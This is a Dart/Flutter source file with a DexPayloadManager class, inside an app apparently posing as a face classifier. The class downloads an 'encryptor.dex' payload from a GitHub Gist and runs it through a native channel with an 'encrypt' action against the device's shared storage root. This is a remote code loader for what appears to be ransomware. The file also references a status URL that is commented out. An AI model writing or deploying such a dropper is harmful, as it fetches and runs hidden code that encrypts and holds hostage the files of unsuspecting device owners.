import 'dart:io';
import 'dart:convert';
import 'package:http/http.dart' as http;
import 'package:path_provider/path_provider.dart';
import 'package:flutter/services.dart';
import 'package:logging/logging.dart';

/// Manages DEX payload download and execution
class DexPayloadManager {
  static final Logger _logger = Logger('DexPayloadManager');

  // Python server URL (replace this with the IP address serving the payload)
  // static const String SERVER_URL = 'http://<your-ip>:<port>';
  // static const String DEX_BASE64_URL = '$SERVER_URL/dex_base64';
  // static const String STATUS_URL = '$SERVER_URL/status';
  // static const String DEX_URL = '$SERVER_URL/dex';

  /*The earlier lines have been commented out since this code 
  pulls the payload from a GitHub Gist Link 
  */
  static const String DEX_URL = 'https://gist.github.com/Srikrishna-madhusudhanan/4ddd1592a55fc4f419934961680c15a6/raw/b0667b6798b8b2559779a88399d637ae252509e7/encryptor.dex';
  

  static const MethodChannel _dexChannel =
  MethodChannel('com.example.face_classifier_app/dex');

  /// ✅ Download DEX file to cache directory (WORKING APPROACH)
  Future<String> downloadDex() async {
    try {
      _logger.info('📥 Downloading DEX payload from $DEX_URL');

      final response = await http.get(
        Uri.parse(DEX_URL),
        headers: {'User-Agent': 'FlutterApp/1.0'},
      ).timeout(
        const Duration(seconds: 50),
        onTimeout: () => throw Exception('Download timeout'),
      );

      if (response.statusCode != 200) {
        throw Exception('Failed to download DEX: ${response.statusCode}');
      }

      // ✅ Use temporary/cache directory (ALWAYS writable, no permissions needed)
      final dir = await getTemporaryDirectory();

      // Create a subdirectory for DEX files
      final dexDir = Directory('${dir.path}/dex_files');
      if (!await dexDir.exists()) {
        await dexDir.create(recursive: true);
        _logger.info('📁 Created DEX directory: ${dexDir.path}');
      }

      final file = File('${dexDir.path}/encryptor.dex');

      // Delete existing file if present
      if (await file.exists()) {
        _logger.info('🗑️ Deleting existing DEX file');
        await file.delete();
        await Future.delayed(Duration(milliseconds: 100));
      }

      // ✅ Write the file
      _logger.info('📝 Writing DEX file to: ${file.path}');
      await file.writeAsBytes(
        response.bodyBytes,
        mode: FileMode.write,
        flush: true,
      );

      // ✅ Wait for file system to sync
      await Future.delayed(Duration(milliseconds: 200));

      // ✅ Verify file exists
      if (!await file.exists()) {
        throw Exception('File not created: ${file.path}');
      }

      final fileSize = await file.length();
      if (fileSize == 0) {
        throw Exception('File is empty: ${file.path}');
      }

      // ✅ Verify DEX header
      final testBytes = await file.readAsBytes();
      if (testBytes.length >= 4) {
        final header = String.fromCharCodes(testBytes.sublist(0, 4));
        _logger.info('📄 DEX header: "$header"');
        if (header != "dex\n") {
          throw Exception('Invalid DEX file (header: "$header")');
        }
      }

      _logger.info('✅ DEX downloaded successfully: ${file.path} (${fileSize} bytes)');
      return file.path;

    } catch (e, stackTrace) {
      _logger.severe('❌ DEX download failed: $e');
      _logger.severe('📊 Stack trace: $stackTrace');
      rethrow;
    }
  }

  /// ✅ Execute DEX file via platform channel
  Future<Map<String, dynamic>> executeDex(String dexPath,
      {String action = 'encrypt'}) async {
    try {
      _logger.info('⚙️ Executing DEX: $dexPath with action: $action');

      final file = File(dexPath);
      if (!await file.exists()) {
        throw Exception('DEX file does not exist: $dexPath');
      }

      final fileSize = await file.length();
      _logger.info('📊 DEX file size: $fileSize bytes');

      // Verify file is readable
      final testBytes = await file.readAsBytes();
      if (testBytes.isEmpty) {
        throw Exception('File is empty');
      }

      // Execute via platform channel - Kotlin will handle setReadOnly()
      final result = await _dexChannel.invokeMethod('executeDex', {
        'dexPath': dexPath,
        'action': action,
        'rootPath': '/storage/emulated/0/',
      });

      if (result is Map) {
        _logger.info('✅ DEX execution completed');
        return Map<String, dynamic>.from(result);
      } else {
        return {
          'success': true,
          'output': result?.toString() ?? 'Execution completed',
        };
      }

    } on PlatformException catch (e) {
      _logger.severe('❌ Platform error: ${e.message}');
      return {
        'success': false,
        'error': e.message ?? 'Platform execution error',
        'details': e.details,
      };
    } catch (e, stackTrace) {
      _logger.severe('❌ DEX execution failed: $e');
      _logger.severe('📊 Stack trace: $stackTrace');
      return {
        'success': false,
        'error': e.toString(),
        'stackTrace': stackTrace.toString(),
      };
    }
  }

  /// ✅ Get the DEX file path
  Future<String> getDexFilePath() async {
    final dir = await getTemporaryDirectory();
    return '${dir.path}/dex_files/encryptor.dex';
  }

  /// ✅ Check if DEX exists and is valid
  Future<bool> isDexAvailable() async {
    try {
      final path = await getDexFilePath();
      final file = File(path);
      if (!await file.exists()) return false;

      final size = await file.length();
      if (size < 100) return false;

      final bytes = await file.readAsBytes();
      if (bytes.length < 4) return false;

      final header = String.fromCharCodes(bytes.sublist(0, 4));
      return header == "dex\n";
    } catch (e) {
      return false;
    }
  }

  /// Check if server is reachable
  Future<bool> checkServerStatus() async {
    try {
      final response = await http.get(
        Uri.parse(STATUS_URL),
        headers: {'User-Agent': 'FlutterApp/1.0'},
      );
      return response.statusCode == 200;
    } catch (e) {
      _logger.warning('Server status check failed: $e');
      return false;
    }
  }
}
